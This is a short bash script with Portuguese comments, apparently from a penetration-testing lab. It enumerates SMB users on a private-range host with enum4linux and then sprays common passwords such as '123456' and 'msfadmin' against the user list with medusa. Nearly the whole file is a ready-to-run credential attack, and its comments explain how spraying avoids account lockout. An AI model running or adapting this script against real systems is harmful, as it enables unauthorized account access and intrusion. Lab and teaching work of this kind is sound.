#!/bin/bash
# Password spraying em SMB com enumeração prévia de usuários

ALVO="192.168.56.102"

echo "[*] Etapa 1 - Enumeração de usuários via SMB"
enum4linux -U "$ALVO" | tee ../evidencias/enum4linux_output.txt
# Alternativas de enumeração:
# smbclient -L //$ALVO/ -N
# nmap -p 445 --script smb-enum-users $ALVO

echo "[*] Etapa 2 - Password spraying (uma senha comum contra vários usuários)"
# Diferente do brute force clássico: aqui fixamos a senha e variamos o usuário,
# reduzindo o risco de lockout de conta.
for SENHA in "123456" "password" "admin" "msfadmin"; do
  echo "--- Testando senha: $SENHA ---"
  medusa -h "$ALVO" -U ../wordlists/usuarios.txt -p "$SENHA" -M smbnt
done
